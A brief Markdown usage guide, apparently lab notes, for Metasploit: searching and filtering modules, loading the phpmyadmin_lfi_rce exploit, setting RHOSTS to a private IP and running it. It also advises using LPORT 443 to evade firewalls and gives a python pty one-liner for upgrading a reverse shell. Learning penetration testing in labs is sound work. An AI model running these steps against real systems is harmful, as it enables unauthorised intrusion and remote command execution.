# Usage

```search <phpmyadmin>```: Search for modules 

```grep <2018> search <phpmyadmin>```: Filter search for specific disclosure years


<img width="1449" height="87" alt="image" src="https://github.com/user-attachments/assets/c3e2a6fd-80ca-4956-a44c-a5899fc881fd" />



```use <exploit/multi/http/phpmyadmin_lfi_rce>```: Choose a module to work with

```options```: display all options for module, check all required settings

```set <RHOSTS> <10.0.5.28>```: Set a setting to a value (here I am setting Remote Hosts to my target's IP 

```exploit```: Runs the exploit

<img width="1002" height="413" alt="image" src="https://github.com/user-attachments/assets/481942c1-02ef-4748-9501-3faa81a98f41" />


- Setting the LPORT to 443 is important because many firewalls block metasploits default port 4444, sysadmins typically allow ports like 443 or 22.

- Once a shell is created typing ```python3 -c 'import pty;pty.spawn("/bin/bash")'``` creates a usable terminal for you to execute commands in.

